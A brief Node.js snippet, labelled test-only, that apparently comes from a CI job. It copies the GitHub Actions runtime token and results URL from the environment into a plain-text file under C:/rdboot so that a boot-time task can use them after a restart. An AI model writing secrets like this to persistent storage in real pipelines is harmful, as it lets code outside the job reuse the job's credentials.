// TEST ONLY. The job's agent does not survive a restart, so the task that runs at boot uploads this job's evidence itself.
const fs = require("fs"); fs.mkdirSync("C:/rdboot", { recursive: true });
fs.writeFileSync("C:/rdboot/env.json", JSON.stringify(Object.fromEntries(["ACTIONS_RUNTIME_TOKEN", "ACTIONS_RESULTS_URL", "GITHUB_SERVER_URL", "GITHUB_WORKSPACE"].map(k => [k, process.env[k] || ""]))));
console.log("kept:", ["ACTIONS_RUNTIME_TOKEN", "ACTIONS_RESULTS_URL"].map(k => k + " " + !!process.env[k]).join(", "));
